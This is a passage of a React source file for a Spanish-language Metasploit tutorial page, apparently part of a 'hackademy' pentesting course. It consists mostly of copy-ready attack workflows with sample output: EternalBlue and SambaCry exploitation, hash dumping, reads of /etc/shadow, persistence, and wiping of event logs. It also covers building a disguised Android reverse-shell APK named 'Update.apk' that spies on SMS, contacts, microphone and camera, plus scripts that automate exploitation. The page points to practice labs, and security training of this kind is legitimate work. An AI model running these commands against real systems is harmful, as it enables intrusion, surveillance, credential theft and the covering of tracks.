              {copied === 'code-eb' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# FASE 1: RECONOCIMIENTO
msf6 > db_nmap -sV -p 445 192.168.1.100
[*] Nmap: 445/tcp open  microsoft-ds Microsoft Windows 7 Ultimate 7601 Service Pack 1

# FASE 2: BUSCAR EXPLOIT
msf6 > search eternalblue
Matching Modules
================
   #  Name                                           Disclosure Date  Rank     Check  Description
   -  ----                                           ---------------  ----     -----  -----------
   0  exploit/windows/smb/ms17_010_eternalblue       2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption

# FASE 3: CONFIGURAR EXPLOIT
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > show options
msf6 > set RHOSTS 192.168.1.100
msf6 > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST 192.168.1.50
msf6 > set LPORT 4444

# FASE 4: VERIFICAR Y EXPLOTAR
msf6 > check
[*] 192.168.1.100:445 - The target is vulnerable.

msf6 > exploit

[*] Started reverse TCP handler on 192.168.1.50:4444
[*] Sending stage (200262 bytes) to 192.168.1.100
[*] Meterpreter session 1 opened (192.168.1.50:4444 -> 192.168.1.100:49158)

# FASE 5: POST-EXPLOTACIÓN
meterpreter > getuid
Server username: NT AUTHORITY\\SYSTEM
meterpreter > sysinfo
Computer        : WIN-7-TARGET
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x64/windows

# FASE 6: RECOLECTAR CREDENCIALES
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Usuario:1001:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::

# FASE 7: MIGRAR A PROCESO ESTABLE
meterpreter > ps | grep explorer
1234   1234   explorer.exe  x64   0   WIN-7-TARGET\\Usuario
meterpreter > migrate 1234
[*] Migrating to 1234
[*] Successfully migrated to process 1234

# FASE 8: PERSISTENCIA
meterpreter > run persistence -U -X -p 4444 -r 192.168.1.50
[*] Creating persistent script: /root/.msf4/logs/persistence/WIN-7-TARGET_20250101.1234/WIN-7-TARGET_20250101.1234.rc
[*] Installing persistent agent

# FASE 9: LIMPIAR RASTROS
meterpreter > clearev
[*] Wiping 123 records from Application...
[*] Wiping 456 records from System...
[*] Wiping 789 records from Security...`}
          </code></pre>
        </div>

        <h3>2. Explotación de Linux (SambaCry)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Workflow completo SambaCry</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`use exploit/linux/samba/is_known_pipename
set RHOSTS 192.168.1.100
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
exploit`, 'code-samba')}
            >
              {copied === 'code-samba' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# FASE 1: DETECTAR SAMBA VULNERABLE
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.1.100
run

[+] 192.168.1.100:139    - Host is running Samba 3.5.0 (vulnerable)

# FASE 2: EXPLOTAR
use exploit/linux/samba/is_known_pipename
set RHOSTS 192.168.1.100
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
exploit

[*] Started reverse TCP handler on 192.168.1.50:4444
[*] 192.168.1.100:139 - Using location \\192.168.1.100\exploitable for the path
[*] Sending stage (3020772 bytes) to 192.168.1.100
[*] Meterpreter session 1 opened (192.168.1.50:4444 -> 192.168.1.100:45678)

# FASE 3: POST-EXPLOTACIÓN
meterpreter > getuid
Server username: uid=0, gid=0, euid=0, egid=0
meterpreter > sysinfo
Computer     : 192.168.1.100
OS           : Ubuntu 14.04 (Linux 3.13.0-32-generic)
Architecture : x64
Meterpreter  : x64/linux

# FASE 4: SHELL Y COMANDOS LINUX
meterpreter > shell
python -c 'import pty;pty.spawn("/bin/bash")'
root@target:~# id
uid=0(root) gid=0(root) groups=0(root)
root@target:~# cat /etc/shadow
root@target:~# cat /etc/passwd

# FASE 5: RECOLECTAR INFORMACIÓN
meterpreter > run post/linux/gather/enum_configs
meterpreter > run post/linux/gather/enum_network
meterpreter > run post/linux/gather/hashdump

# FASE 6: PERSISTENCIA LINUX
meterpreter > run post/linux/manage/sshkey_persistence
set SESSION 1
run`}
          </code></pre>
        </div>

        <h3>3. Explotación de Android</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Generar APK malicioso</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -o evil.apk

# Listener
use exploit/multi/handler
set PAYLOAD android/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
exploit`, 'code-android')}
            >
              {copied === 'code-android' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. GENERAR APK MALICIOSO
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -o Update.apk

# 2. OPCIONES ADICIONALES (personalizar icono, nombre)
# Firmar APK (requiere keytool)
keytool -genkey -V -keystore mykey.keystore -alias alias_name -keyalg RSA -keysize 2048 -validity 10000
jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore mykey.keystore Update.apk alias_name

# 3. INICIAR LISTENER
use exploit/multi/handler
set PAYLOAD android/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
exploit -j

# 4. UNA VEZ INSTALADO EN EL DISPOSITIVO
[*] Sending stage (73290 bytes) to 192.168.1.101
[*] Meterpreter session 1 opened (192.168.1.50:4444 -> 192.168.1.101:45678)

# 5. COMANDOS ANDROID ESPECÍFICOS
meterpreter > help

# Información del dispositivo
meterpreter > dump_contacts       # Exportar contactos
meterpreter > dump_sms             # Exportar SMS
meterpreter > geolocate            # Obtener ubicación GPS
meterpreter > wlan_geolocate       # Geolocalización por WiFi
meterpreter > check_root           # Verificar si dispositivo está rooteado

# Control del dispositivo
meterpreter > record_mic -d 10     # Grabar micrófono 10 segundos
meterpreter > webcam_list          # Listar webcams
meterpreter > webcam_snap          # Tomar foto
meterpreter > send_sms -d +1234567890 -t "Mensaje"  # Enviar SMS

# Sistema de archivos
meterpreter > ls
meterpreter > download /sdcard/DCIM/Camera/photo.jpg
meterpreter > upload /tmp/backdoor.apk /sdcard/Download/`}
          </code></pre>
        </div>

        <h2>Database Integration</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Trabajar con base de datos PostgreSQL</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`msfdb init
db_status
hosts
services
vulns
loot`, 'code-db')}
            >
              {copied === 'code-db' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# INICIALIZAR BASE DE DATOS
sudo msfdb init
sudo msfdb start
sudo msfdb status

# EN MSCONSOLE
msf6 > db_status
[*] postgresql connected to msf

# IMPORTAR ESCANEOS
msf6 > db_import /path/to/nmap.xml
msf6 > db_import /path/to/nessus.nessus

# ESCANEAR DIRECTAMENTE A BD
msf6 > db_nmap -sV -p 1-1000 192.168.1.100

# CONSULTAR RESULTADOS
msf6 > hosts
msf6 > services
msf6 > vulns
msf6 > loot
msf6 > creds

# FILTRAR RESULTADOS
msf6 > services -p 445
msf6 > services -c open -p 80,443
msf6 > hosts -c address,os_flavor

# EXPORTAR RESULTADOS
msf6 > hosts -o /tmp/hosts.csv
msf6 > services -o /tmp/services.xml

# BUSCAR VULNERABILIDADES EN BD
msf6 > vulns -p 445
msf6 > vulns --search ms17-010

# TRABAJAR CON CREDENCIALES
msf6 > creds
msf6 > creds add user:admin pass:password
msf6 > creds -o /tmp/creds.csv`}
          </code></pre>
        </div>

        <h2>Resource Scripts (Automatización)</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Crear y usar scripts .rc</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`cat > auto.rc << EOF
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
exploit -j -z
EOF

msfconsole -r auto.rc`, 'code-rc')}
            >
              {copied === 'code-rc' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. CREAR SCRIPT DE ESCANEO AUTOMÁTICO
cat > scan.rc << 'EOF'
# Auto scan script
db_nmap -sV -p 1-1000 192.168.1.0/24
hosts
services
vulns
EOF

msfconsole -r scan.rc

# 2. SCRIPT DE AUTO-EXPLOTACIÓN
cat > autoexploit.rc << 'EOF'
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
set AutoRunScript post/windows/manage/migrate
exploit -j -z

use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
run -j
EOF

# 3. SCRIPT DE POST-EXPLOTACIÓN
cat > post.rc << 'EOF'
sessions -u 1
sleep 5
sessions -i 2
sysinfo
getuid
hashdump
run post/windows/gather/enum_logged_on_users
run persistence -U -X -p 4444 -r 192.168.1.50
background
EOF

# 4. EJECUTAR MÚLTIPLES COMANDOS EN MÁQUINA VÍCTIMA
cat > commands.rc << 'EOF'
sessions -i 1
shell
whoami
ipconfig
net users
net localgroup administrators
exit
background
EOF

# 5. BÚSQUEDA AUTOMÁTICA DE EXPLOITS
cat > search.rc << 'EOF'
db_nmap -sV 192.168.1.100
vulns
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
check
exit
EOF

# EJECUTAR
msfconsole -q -r search.rc`}
          </code></pre>
        </div>

        <h2>Cheat Sheet Rápido</h2>

        <div className="tip-box">
          <strong>📋 COMANDOS MÁS ÚTILES:</strong>
          <pre style={{ background: '#0a0a0a', padding: '0.5rem', borderRadius: '4px', marginTop: '0.5rem' }}>
{`# Búsqueda
search <vuln>
use <exploit>

# Configuración
show options
set <OPTION> <value>
setg <OPTION> <value>  # global

# Ejecución
check
exploit
exploit -j -z  # background

# Sesiones
sessions -l
sessions -i <id>

# Post
sessions -u <id>  # upgrade to meterpreter
run <post_module>

# Database
db_nmap <target>
hosts
services
vulns`}
          </pre>
        </div>

        <h2>Laboratorios Recomendados</h2>
        <ul>
          <li><strong>Metasploitable 2/3:</strong> Máquina vulnerable para practicar (descargar de SourceForge)</li>
          <li><strong>HackTheBox:</strong> Máquinas fáciles: Legacy, Blue, Lame</li>
          <li><strong>TryHackMe:</strong> Rooms "Metasploit", "Metasploit Introduction", "Ultimate Metasploit"</li>
          <li><strong>VulnHub:</strong> Kioptrix, FristiLeaks, Stapler</li>
          <li><strong>PentesterLab:</strong> Ejercicios específicos de Metasploit</li>
        </ul>

        <h2>Recursos Adicionales</h2>
        <ul>
          <li>
            <a href="https://www.offensive-security.com/metasploit-unleashed/" target="_blank" rel="noopener noreferrer">
              Metasploit Unleashed (gratuito)
            </a> - La guía más completa
          </li>
          <li>
            <a href="https://www.rapid7.com/products/metasploit/resources/" target="_blank" rel="noopener noreferrer">
              Rapid7 Metasploit Resources
            </a> - Documentación oficial
          </li>
          <li>
            <a href="https://github.com/rapid7/metasploit-framework/wiki" target="_blank" rel="noopener noreferrer">
              Metasploit Wiki
            </a> - GitHub Wiki
          </li>
          <li>
            <a href="https://www.youtube.com/playlist?list=PLBf0hzazHTGOepimLQHJiTGLIeM8fkpIN" target="_blank" rel="noopener noreferrer">
              IppSec YouTube
            </a> - Walkthroughs de HTB con Metasploit
          </li>
        </ul>

        <div className="note-box">
          <strong>🚀 PRÓXIMOS PASOS:</strong>
          <ul>
            <li>Aprende a escribir módulos propios en Ruby</li>
            <li>Practica con máquinas que requieran múltiples exploits</li>
            <li>Combina Metasploit con otras herramientas (Nmap, Nessus, Burp)</li>
            <li>Estudia técnicas de evasión avanzada</li>
            <li>Obtén certificaciones: OSCP, eCPPT, GPEN</li>
          </ul>
        </div>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/idor" className="nav-button prev">
          ← IDOR Vulnerabilities
        </a>
        <a href="/hackademy/privilege-escalation" className="nav-button next">
          Privilege Escalation →
        </a>
      </footer>
    </div>
  );
};

export default Metasploit;